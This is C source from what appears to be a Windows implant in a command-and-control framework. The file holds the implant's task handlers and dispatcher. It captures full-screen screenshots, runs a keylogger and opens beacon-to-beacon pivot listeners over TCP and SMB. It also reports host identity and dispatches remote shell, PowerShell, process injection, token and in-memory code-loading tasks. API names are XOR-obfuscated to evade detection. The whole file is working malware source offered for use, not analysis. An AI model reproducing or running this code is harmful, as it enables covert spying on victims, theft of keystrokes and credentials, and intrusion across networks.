static void do_screenshot(const wire_task *task, size_t count, task_result *out)
{
    (void)count;
    /* Capture needs the user32/gdi32 slots; NULL when those modules are
     * missing/stripped on the host. */
    if (!api.GetSystemMetrics || !api.GetDC || !api.ReleaseDC ||
        !api.CreateCompatibleDC || !api.CreateCompatibleBitmap ||
        !api.SelectObject || !api.BitBlt || !api.DeleteDC || !api.DeleteObject) {
        result_fail(out, "user32/gdi32 screenshot APIs unavailable");
        return;
    }
    int png = !(task->flags & WIRE_SCREENSHOT_JPEG); /* default PNG */
    LONG quality = task->quality ? (LONG)task->quality : 75;
    if (quality < 1) {
        quality = 1;
    }
    if (quality > 100) {
        quality = 100;
    }

    /* Module + entry-point names are XOR-encoded (api_names.def) and
     * decoded onto the stack; *name* is reused per lookup because
     * GetProcAddress resolves immediately and keeps nothing. */
    char mod[PIC_XSTR_MAX_LEN + 1];
    char name[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(mod, gdiplus_dll);
    HMODULE gdiplus = api.LoadLibraryA(mod);
    if (!gdiplus) {
        result_fail(out, "gdiplus.dll could not be loaded (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    PIC_XSTR(name, GdiplusStartup);
    fn_gdiplus_startup   p_startup  = (fn_gdiplus_startup)(void *)api.GetProcAddress(gdiplus, name);
    PIC_XSTR(name, GdiplusShutdown);
    fn_gdiplus_shutdown  p_shutdown = (fn_gdiplus_shutdown)(void *)api.GetProcAddress(gdiplus, name);
    PIC_XSTR(name, GdipCreateBitmapFromHBITMAP);
    fn_gdip_create_bitmap p_bitmap  = (fn_gdip_create_bitmap)(void *)api.GetProcAddress(gdiplus, name);
    PIC_XSTR(name, GdipSaveImageToFile);
    fn_gdip_save_image   p_save     = (fn_gdip_save_image)(void *)api.GetProcAddress(gdiplus, name);
    PIC_XSTR(name, GdipDisposeImage);
    fn_gdip_dispose_image p_dispose = (fn_gdip_dispose_image)(void *)api.GetProcAddress(gdiplus, name);
    if (!p_startup || !p_shutdown || !p_bitmap || !p_save || !p_dispose) {
        api.FreeLibrary(gdiplus);
        result_fail(out, "gdiplus.dll is missing required exports");
        return;
    }

    ULONG_PTR gdi_token = 0;
    gdiplus_startup_input input;
    memset(&input, 0, sizeof(input));
    input.GdiplusVersion = 1;
    if (p_startup(&gdi_token, &input, NULL) != 0) {
        api.FreeLibrary(gdiplus);
        result_fail(out, "GdiplusStartup failed");
        return;
    }

    /* Capture the full virtual screen (all monitors). */
    int ox = api.GetSystemMetrics(SM_XVIRTUALSCREEN);
    int oy = api.GetSystemMetrics(SM_YVIRTUALSCREEN);
    int width = api.GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int height = api.GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (width <= 0 || height <= 0) {
        ox = oy = 0;
        width = api.GetSystemMetrics(SM_CXSCREEN);
        height = api.GetSystemMetrics(SM_CYSCREEN);
    }

    void *image = NULL;
    HDC screen = api.GetDC(NULL);
    HDC mem_dc = api.CreateCompatibleDC(screen);
    HBITMAP bmp = api.CreateCompatibleBitmap(screen, width, height);
    HBITMAP old_bmp = bmp ? api.SelectObject(mem_dc, bmp) : NULL;
    BOOL blt_ok = bmp &&
                  api.BitBlt(mem_dc, 0, 0, width, height, screen, ox, oy, SRCCOPY);

    const GUID *encoder = png ? &GDIPLUS_CLSID_PNG : &GDIPLUS_CLSID_JPEG;
    gdiplus_encoder_parameters ep;
    memset(&ep, 0, sizeof(ep));
    ep.Count = 1;
    ep.Parameter[0].Guid = GDIPLUS_QUALITY_GUID;
    ep.Parameter[0].NumberOfValues = 1;
    ep.Parameter[0].Type = 4; /* EncoderParameterValueTypeLong */
    ep.Parameter[0].Value = &quality;

    if (blt_ok && p_bitmap(bmp, NULL, &image) == 0) {
        /* ONE canonical WIDE temp name: GDI+ saves through it, and the
         * read-back/delete use its CP_ACP rendering. The old A pair +
         * a CP_UTF8 conversion mixed codepages, so on a non-ASCII temp
         * path the save went to a different (replacement-char) name
         * than the read/delete - capture failed and left a stray file. */
        wchar_t temp_dir[MAX_PATH] = L"";
        wchar_t tmp_w[MAX_PATH] = L"";
        int have_tmp = 0;
        if (api.GetTempPathW(sizeof(temp_dir) / sizeof(temp_dir[0]),
                             temp_dir) &&
            api.GetTempFileNameW(temp_dir, L"gde", 0, tmp_w)) {
            have_tmp = 1;
        }
        char tmp[MAX_PATH];
        int tmp_ok = 0;
        if (have_tmp) {
            int tn = api.WideCharToMultiByte(CP_ACP, 0, tmp_w, -1, tmp,
                                             sizeof(tmp), NULL, NULL);
            tmp_ok = tn > 0;
        }
        if (tmp_ok) {
            /* PNG ignores encoder params; JPEG takes the quality one. */
            if (p_save(image, tmp_w, encoder, png ? NULL : &ep) == 0) {
                size_t len = 0;
                char *blob = read_whole_file(tmp, &len);
                if (blob && len > 0 && len <= IMPLANT_MAX_FILE) {
                    out->data = blob;         /* raw PNG/JPEG bytes */
                    out->data_len = len;
                    out->exit_code = 0;
                    char summary[128];
                    snprintf(summary, sizeof(summary),
                             "%dx%d %s, %lu bytes", width, height,
                             png ? "png" : "jpeg", (unsigned long)len);
                    summary[sizeof(summary) - 1] = '\0';
                    out->stdout_str = xstrdup(summary);
                } else {
                    xfree(blob);
                }
            }
            api.DeleteFileA(tmp);
        }
    }

    if (old_bmp) {
        api.SelectObject(mem_dc, old_bmp);
    }
    if (bmp) {
        api.DeleteObject(bmp);
    }
    if (mem_dc) {
        api.DeleteDC(mem_dc);
    }
    api.ReleaseDC(NULL, screen);
    if (image) {
        p_dispose(image);
    }
    p_shutdown(gdi_token);
    api.FreeLibrary(gdiplus);

    if (!out->data) {
        result_fail(out, "screenshot capture failed (error %lu)",
                    (unsigned long)api.GetLastError());
    }
}

/* ------------------------------------------------------------------ */
/* keylog                                                             */
/* ------------------------------------------------------------------ */

/* Wire task 20 (docs/protocol.md "Keylogger"): the action rides TK_PATH
 * (task->path), the auto-flush interval reuses TK_SECONDS (task->seconds)
 * and the buffer cap reuses TK_QUALITY (task->quality) - plain u32 slots
 * interpreted per task type. start/flush/stop semantics (full buffer on
 * stop, delta on flush, "already active" on a redundant start) live in
 * keylog.c and are documented in docs/protocol.md. */
static void do_keylog(const wire_task *task, size_t count, task_result *out)
{
    (void)count;
    const char *action = task->path.data;
    if (!action || !*action) {
        result_fail(out,
                    "keylog requires an 'action' argument (start|stop|flush)");
        return;
    }

    if (strcmp(action, "start") == 0) {
        keylog_mode mode;
        int rc = keylog_start(task->task_id, task->seconds, task->quality,
                              &mode);
        if (rc == 1) {
            /* redundant start: report the running session, no restart */
            out->exit_code = 0;
            char msg[128];
            pic_snprintf(msg, sizeof(msg), "keylog already active (%s)",
                         mode == KEYLOG_MODE_HOOK ? "hook" : "poll");
            out->stdout_str = xstrdup(msg);
            return;
        }
        if (rc != 0) {
            result_fail(out, "keylog start failed (hook/poll APIs unavailable "
                             "or out of memory)");
            return;
        }
        out->exit_code = 0;
        char msg[160];
        if (task->seconds > 0) {
            pic_snprintf(msg, sizeof(msg),
                         "keylog active (%s), flushing every %lu seconds",
                         mode == KEYLOG_MODE_HOOK ? "hook" : "poll",
                         (unsigned long)task->seconds);
        } else {
            pic_snprintf(msg, sizeof(msg),
                         "keylog active (%s), manual flush/stop only",
                         mode == KEYLOG_MODE_HOOK ? "hook" : "poll");
        }
        out->stdout_str = xstrdup(msg);
        return;
    }

    if (strcmp(action, "stop") == 0 || strcmp(action, "flush") == 0) {
        strbuf sb;
        sb_init(&sb);
        int rc = strcmp(action, "stop") == 0 ? keylog_stop(&sb)
                                             : keylog_flush(&sb);
        if (rc != 0) {
            sb_free(&sb);
            result_fail(out, "keylog %s: not running", action);
            return;
        }
        out->exit_code = 0;
        /* hand the buffer over; empty capture gets a placeholder so the
         * operator sees a sane result, not a blank line */
        out->stdout_str = sb.data
                              ? sb.data
                              : xstrdup(strcmp(action, "stop") == 0
                                            ? "(no keystrokes captured)"
                                            : "(no new keystrokes)");
        return;
    }

    result_fail(out, "unknown keylog action '%s' (start|stop|flush)", action);
}

/* ------------------------------------------------------------------ */
/* pivot                                                               */
/* ------------------------------------------------------------------ */

/* The pivot task starts the beacon->beacon relay listener (pivot.c). The
 * legacy encoding is port=TK_PID and bind=TK_PATH. Typed tasks may instead
 * carry type in TK_PATH or TK_ARG, with bind/pipe in the other string slot;
 * accepting both keeps old payloads and new servers wire-compatible. */
static int pv_string_is(const char *s, const char *want)
{
    return s && strcmp(s, want) == 0;
}

static void do_pivot(const wire_task *task, size_t count, task_result *out)
{
    (void)count; /* wire_args_list currently exposes the parsed list directly */
    const char *type = NULL;
    const char *endpoint = NULL;
    const char *pending_key = NULL;
    int allow_all = 0;
    int allow_seen = 0;
    int pending_allow = 0;

    const wire_str *args = wire_args_list(task, count);
    int args_have_type = 0;
    for (size_t i = 0; args && i < task->count; i++) {
        if (pv_string_is(args[i].data, "tcp") ||
            pv_string_is(args[i].data, "smb")) {
            args_have_type = 1;
            break;
        }
    }
    if (args_have_type) {
        /* Current servers put the selector in TK_ARG and the endpoint in
         * TK_PATH. The endpoint may itself be named "tcp" or "smb". */
        if (task->path.data && *task->path.data) {
            endpoint = task->path.data;
        }
    } else if ((pv_string_is(task->path.data, "tcp") ||
                pv_string_is(task->path.data, "smb")) &&
               !task->pid && !(task->flags & PIVOT_SMB)) {
        /* Alternative typed encoding: selector in the primary string. */
        type = task->path.data;
    } else if (task->path.data && *task->path.data) {
        endpoint = task->path.data;
    }

    for (size_t i = 0; args && i < task->count; i++) {
        const char *s = args[i].data;
        if (!s || !*s) {
            continue;
        }
        if (pending_allow) {
            if (pv_string_is(s, "true") || pv_string_is(s, "1") ||
                pv_string_is(s, "false") || pv_string_is(s, "0")) {
                allow_all = pv_string_is(s, "true") || pv_string_is(s, "1");
                allow_seen = 1;
                pending_allow = 0;
                continue;
            }
            pending_allow = 0; /* a bare allow_all flag, then the pipe value */
        }
        if (pending_key) {
            endpoint = s;
            pending_key = NULL;
            continue;
        }
        if (pv_string_is(s, "tcp") || pv_string_is(s, "smb")) {
            type = s;
        } else if (pv_string_is(s, "bind") || pv_string_is(s, "pipe")) {
            pending_key = s;
        } else if (pv_string_is(s, "allow_all") ||
                   pv_string_is(s, "--allow-all")) {
            allow_all = 1;
            allow_seen = 1;
            pending_allow = 1;
        } else if (endpoint &&
                   (pv_string_is(s, "true") || pv_string_is(s, "1") ||
                    pv_string_is(s, "false") || pv_string_is(s, "0"))) {
            allow_all = pv_string_is(s, "true") || pv_string_is(s, "1");
            allow_seen = 1;
        } else if (!endpoint) {
            endpoint = s;
        }
    }

    /* A few servers use flag bits rather than another string slot. The high
     * bits are disjoint from the existing upload flags; the small values are
     * accepted only for pivot, where those bits have no other meaning. */
    if ((task->flags & 0x80000000u) || (task->flags & PIVOT_SMB)) {
        type = "smb";
    } else if ((task->flags & 0x40000000u) && !type) {
        type = "tcp";
    }
    if ((task->flags & 0x40000000u) || (task->flags & PIVOT_ALLOW_ALL)) {
        allow_all = 1;
        allow_seen = 1;
    }
    if (!type) {
        /* A UNC/bare pipe endpoint is unambiguous enough to select SMB;
         * otherwise retain the original TCP task behavior. */
        type = endpoint && (strchr(endpoint, '\\') || strchr(endpoint, '/'))
                   ? "smb"
                   : "tcp";
    }

    if (strcmp(type, "smb") == 0 && !allow_seen) {
        /* SMB has no port or timing fields, so permissive encoders may reuse
         * one scalar slot for this Boolean. */
        if (task->pid == 1 || task->seconds == 1 || task->jitter == 1 ||
            task->quality == 1 ||
            (task->data_len == 1 && task->data &&
             *(const uint8_t *)task->data)) {
            allow_all = 1;
        }
    }

    if (strcmp(type, "smb") == 0) {
        if (!endpoint || !*endpoint) {
            result_fail(out, "pivot SMB requires a pipe name");
            return;
        }
        int rc = pivot_start_smb(endpoint, allow_all);
        if (rc == 1) {
            out->exit_code = 0;
            char msg[320];
            pic_snprintf(msg, sizeof(msg),
                         "pivot SMB listener already active on %s", endpoint);
            out->stdout_str = xstrdup(msg);
            return;
        }
        if (rc != 0) {
            result_fail(out, "pivot SMB listener failed for pipe %s", endpoint);
            return;
        }
        out->exit_code = 0;
        char msg[360];
        pic_snprintf(msg, sizeof(msg),
                     "pivot SMB listener active on %s (point an smb-transport "
                     "implant at it)", endpoint);
        out->stdout_str = xstrdup(msg);
        return;
    }
    if (strcmp(type, "tcp") != 0) {
        result_fail(out, "pivot requires type 'tcp' or 'smb'");
        return;
    }

    uint32_t port = task->pid;
    if (!port) {
        /* Optional compatibility with typed encoders that use another
         * scalar slot for the port; legacy tasks always use TK_PID. */
        port = task->seconds ? task->seconds : task->quality;
    }
    if (!port || port > 65535) {
        result_fail(out, "pivot requires a port (1-65535)");
        return;
    }
    int rc = pivot_start(port, endpoint);
    if (rc == 1) {
        out->exit_code = 0;
        char msg[96];
        pic_snprintf(msg, sizeof(msg), "pivot listener already active on "
                                       "port %u", (unsigned)port);
        out->stdout_str = xstrdup(msg);
        return;
    }
    if (rc != 0) {
        result_fail(out, "pivot listener failed (bind/listen on port %u)",
                    (unsigned)port);
        return;
    }
    out->exit_code = 0;
    char msg[160];
    pic_snprintf(msg, sizeof(msg),
                 "pivot listener active on %s:%u (point a tcp-transport "
                 "implant at it)",
                 endpoint && *endpoint ? endpoint : PIVOT_DEFAULT_BIND,
                 (unsigned)port);
    out->stdout_str = xstrdup(msg);
}

/* ------------------------------------------------------------------ */
/* sysinfo                                                            */
/* ------------------------------------------------------------------ */

static void get_os_string(strbuf *sb)
{
    /* XOR-encoded (api_names.def), decoded onto the stack. */
    char mod[PIC_XSTR_MAX_LEN + 1];
    char fn[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(mod, ntdll_dll);
    HMODULE ntdll = api.GetModuleHandleA(mod);
    typedef LONG (NTAPI *RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    RtlGetVersionPtr rtl = NULL;
    if (ntdll) {
        PIC_XSTR(fn, RtlGetVersion);
        rtl = (RtlGetVersionPtr)(void *)api.GetProcAddress(ntdll, fn);
    }
    RTL_OSVERSIONINFOW vi = {0};
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (rtl) {
        rtl(&vi);
    } else {
        vi.dwPlatformId = VER_PLATFORM_WIN32_NT;
        vi.dwMajorVersion = 10;
        vi.dwMinorVersion = 0;
        vi.dwBuildNumber = 0;
    }
    sb_appendf(sb, "Windows %lu.%lu (build %lu)", vi.dwMajorVersion,
               vi.dwMinorVersion, vi.dwBuildNumber);
}

/*
 * The primary adapter's HARDWARE address (IP_ADAPTER_INFO.Address, dotted
 * decimal) - labelled "mac:" by the caller (it used to ride the "ip:"
 * label, handing operators a hardware address where an IP was expected;
 * a real address resolution needs more API surface than it is worth).
 */
static void get_primary_mac(strbuf *sb)
{
    if (!api.GetAdaptersInfo) { /* iphlpapi: optional, absent on stripped hosts */
        sb_appendf(sb, "?");
        return;
    }
    IP_ADAPTER_INFO *adapters = NULL;
    DWORD size = sizeof(adapters);
    if (api.GetAdaptersInfo(adapters, &size) != ERROR_BUFFER_OVERFLOW) {
        sb_appendf(sb, "?");
        return;
    }
    adapters = xmalloc(size);
    if (!adapters) {
        sb_appendf(sb, "?");
        return;
    }
    if (api.GetAdaptersInfo(adapters, &size) == NO_ERROR) {
        for (IP_ADAPTER_INFO *a = adapters; a; a = a->Next) {
            if (a->Type == MIB_IF_TYPE_ETHERNET || a->Type == MIB_IF_TYPE_OTHER) {
                if (a->AddressLength > 0) {
                    char ip[64] = "";
                    int o = 0;
                    for (UINT i = 0; i < a->AddressLength && o < 60; i++) {
                        o += snprintf(ip + o, sizeof(ip) - o, "%s%u",
                                       i ? "." : "", a->Address[i]);
                    }
                    sb_appendf(sb, "%s", ip);
                    break;
                }
            }
        }
    }
    xfree(adapters);
}

/* Returns the parent PID of the current process (0 when the snapshot
 * lookup fails). */
static DWORD get_parent_pid(void)
{
    DWORD ppid = 0;
    DWORD self = api.GetCurrentProcessId();
    HANDLE snap = api.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (api.Process32First(snap, &pe)) {
        do {
            if (pe.th32ProcessID == self) {
                ppid = pe.th32ParentProcessID;
                break;
            }
        } while (api.Process32Next(snap, &pe));
    }
    api.CloseHandle(snap);
    return ppid;
}

int build_identity(strbuf *blob)
{
    if (!blob) {
        return -1;
    }

    /* Slots can be NULL on stripped hosts (the loader leaves unresolved
     * exports NULL by design) - guard before calling. */
    char host[256] = "";
    if (api.GetComputerNameA) {
        DWORD hn_len = sizeof(host);
        if (!api.GetComputerNameA(host, &hn_len)) {
            strcpy(host, "?");
        }
    } else {
        strcpy(host, "?");
    }

    char user[UNLEN + 1] = "";
    if (api.GetUserNameA) {
        DWORD un_len = sizeof(user);
        if (!api.GetUserNameA(user, &un_len)) {
            strcpy(user, "?");
        }
    } else {
        strcpy(user, "?");
    }

    /* os string is rebuilt compactly for the wire record */
    strbuf os;
    sb_init(&os);
    get_os_string(&os);

    SYSTEM_INFO si;
    api.GetNativeSystemInfo(&si);
    const char *arch = si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64
                           ? "x64"
                       : si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL
                           ? "x86"
                       : "other";

    char exe[MAX_PATH] = "";
    DWORD exe_len = api.GetModuleFileNameA(NULL, exe, sizeof(exe));

    /* This process's token integrity level — the client's graph badges
     * High/System implants as privileged. Degrades to "-" (tag omitted)
     * on hosts without the token APIs. */
    char integrity[24] = "-";
    if (api.OpenProcessToken && api.GetCurrentProcess) {
        HANDLE tok = NULL;
        if (api.OpenProcessToken(api.GetCurrentProcess(), TOKEN_QUERY, &tok)) {
            token_integrity_name(tok, integrity, sizeof(integrity));
            api.CloseHandle(tok);
        }
    }
    const int have_integrity = integrity[0] != '-' || integrity[1] != '\0';

    wire_writer w;
    wire_writer_init(&w);
    if (wire_begin(&w, WIRE_CI_OS_INFO) != 0 ||
        wire_put_str(&w, WIRE_OS_HOSTNAME, host) != 0 ||
        wire_put_str(&w, WIRE_OS_USERNAME, user) != 0 ||
        wire_put_str(&w, WIRE_OS_NAME, os.data ? os.data : "") != 0 ||
        wire_put_str(&w, WIRE_OS_ARCH, arch) != 0 ||
        wire_put_u32(&w, WIRE_OS_PID, api.GetCurrentProcessId()) != 0 ||
        wire_put_u32(&w, WIRE_OS_PPID, get_parent_pid()) != 0 ||
        wire_put_str(&w, WIRE_OS_EXE, exe_len ? exe : "?") != 0 ||
        wire_put_u64(&w, WIRE_OS_UPTIME, api.GetTickCount64() / 1000) != 0 ||
        (have_integrity && wire_put_str(&w, WIRE_OS_INTEGRITY, integrity) != 0) ||
        wire_end(&w) != 0) {
        sb_free(&os);
        xfree(w.buf);
        return -1;
    }
    sb_free(&os);

    int rv = sb_append(blob, w.buf, w.len);
    xfree(w.buf);
    return rv;
}

int sysinfo_summary(strbuf *sb, strbuf *blob)
{
    sb_appendf(sb, "host:   ");
    char host[256] = "";
    if (api.GetComputerNameA) {
        DWORD hn_len = sizeof(host);
        if (!api.GetComputerNameA(host, &hn_len)) {
            strcpy(host, "?");
        }
    } else {
        strcpy(host, "?");
    }
    sb_appendf(sb, "%s\n", host);

    sb_appendf(sb, "user:   ");
    char user[UNLEN + 1] = "";
    if (api.GetUserNameA) {
        DWORD un_len = sizeof(user);
        if (!api.GetUserNameA(user, &un_len)) {
            strcpy(user, "?");
        }
    } else {
        strcpy(user, "?");
    }
    sb_appendf(sb, "%s\n", user);

    sb_appendf(sb, "os:     ");
    get_os_string(sb);
    sb_appendf(sb, "\n");

    SYSTEM_INFO si;
    api.GetNativeSystemInfo(&si);
    const char *arch = si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64
                           ? "x64"
                       : si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL
                           ? "x86"
                           : "other";
    sb_appendf(sb, "arch:   %s\n", arch);

    sb_appendf(sb, "mac:    ");
    get_primary_mac(sb);
    sb_appendf(sb, "\n");

    ULONGLONG uptime_ms = api.GetTickCount64();
    sb_appendf(sb, "uptime: %llus\n", uptime_ms / 1000);

    char exe[MAX_PATH] = "";
    DWORD exe_len = api.GetModuleFileNameA(NULL, exe, sizeof(exe));
    sb_appendf(sb, "exe:    %s\n", exe_len ? exe : "?");

    if (blob) {
        /* Same record the startup check-in carries - re-collected here so
         * a sysinfo task can refresh the server's identity record. */
        build_identity(blob);
    }
    return 0;
}

/* The os_info record captured by the most recent sysinfo dispatch. main.c
 * steals it (take-once) and re-emits it on subsequent check-ins. */
static strbuf g_sysinfo_blob;

strbuf sysinfo_take_os_info(void)
{
    strbuf out = g_sysinfo_blob;
    sb_init(&g_sysinfo_blob); /* hand over ownership; leave a clean buffer */
    return out;
}

/* ------------------------------------------------------------------ */
/* dispatch                                                           */
/* ------------------------------------------------------------------ */

static int task_execute_impl(const wire_task *task, size_t count,
                             task_result *out);

/* Logging shim: entry/exit detail for debug builds, then the real work. */
int task_execute(const wire_task *task, size_t count, task_result *out)
{
#ifdef HALITE_DEBUG
    {
        const char *name = wire_task_type_name(task->type);
        debug_log("tasks: executing task %llu '%s'",
                  (unsigned long long)task->task_id, name ? name : "?");
    }
#endif
    int rv = task_execute_impl(task, count, out);
#ifdef HALITE_DEBUG
    {
        const char *name = wire_task_type_name(task->type);
        debug_log("tasks: task %llu '%s' finished (rv=%d status=%d exit=%d%s%s)",
                  (unsigned long long)task->task_id, name ? name : "?",
                  rv, out->status, out->exit_code,
                  out->stdout_str ? ", stdout captured" : "",
                  out->stderr_str ? ", stderr captured" : "");
    }
#endif
    return rv;
}

static int task_execute_impl(const wire_task *task, size_t count,
                             task_result *out)
{
    *out = make_result(task->task_id);

    if (task->type == WIRE_TASK_INVALID) {
        result_fail(out, "task without type");
        return 0;
    }

    switch (task->type) {
    case WIRE_TASK_SYSINFO:
        {
            strbuf sb;
            sb_init(&sb);
            sb_init(&g_sysinfo_blob); /* fresh record for this dispatch */
            sysinfo_summary(&sb, &g_sysinfo_blob);
            out->exit_code = 0;
            out->stdout_str = sb.data ? sb.data : xstrdup("");
            return 0;
        }
    case WIRE_TASK_SHELL:
        do_shell_like(task, count, "cmd.exe", 1, out);
        return 0;
    case WIRE_TASK_POWERSHELL:
        do_shell_like(task, count, "powershell.exe", 0, out);
        return 0;
    case WIRE_TASK_EXEC:
        do_exec(task, count, out);
        return 0;
    case WIRE_TASK_DIR:
        do_dir(task, count, out);
        return 0;
    case WIRE_TASK_ENUM_DIR:
        do_enum_dir(task, count, out);
        return 0;
    case WIRE_TASK_TYPE:
        do_type(task, count, out);
        return 0;
    case WIRE_TASK_DOWNLOAD:
        do_download(task, count, out);
        return 0;
    case WIRE_TASK_UPLOAD:
        do_upload(task, count, out);
        return 0;
    case WIRE_TASK_PS:
        do_ps(task, count, out);
        return 0;
    case WIRE_TASK_PRIVS:
        do_privs(task, count, out);
        return 0;
    case WIRE_TASK_CD:
        do_cd(task, count, out);
        return 0;
    case WIRE_TASK_SCREENSHOT:
        do_screenshot(task, count, out);
        return 0;
    case WIRE_TASK_SPAWN:
        spawn_process(task, count, 0, out);
        return 0;
    case WIRE_TASK_SPAWNAS:
        if (!task->pid) {
            result_fail(out, "missing 'pid' argument");
            return 0;
        }
        spawn_process(task, count, task->pid, out);
        return 0;
    case WIRE_TASK_INJECT:
        do_inject(task, count, out);
        return 0;
    case WIRE_TASK_KILLPROC:
        do_killproc(task, out);
        return 0;
    case WIRE_TASK_DEL:
        do_del(task, count, out);
        return 0;
    case WIRE_TASK_KEYLOG:
        do_keylog(task, count, out);
        return 0;
    case WIRE_TASK_PIVOT:
        do_pivot(task, count, out);
        return 0;
    case WIRE_TASK_BOF:
        do_bof(task, count, out);
        return 0;
    case WIRE_TASK_DOTNET:
        do_dotnet(task, count, out);
        return 0;
    case WIRE_TASK_TOKEN:
        do_token(task, count, out);
        return 0;
    default:
        /* sleep/kill are handled by the beacon loop before dispatch;
         * anything else landing here is a genuinely unknown type. */
        break;
    }

    const char *name = wire_task_type_name(task->type);
    result_fail(out, "unknown task type '%s'", name ? name : "?");
    return 0;
}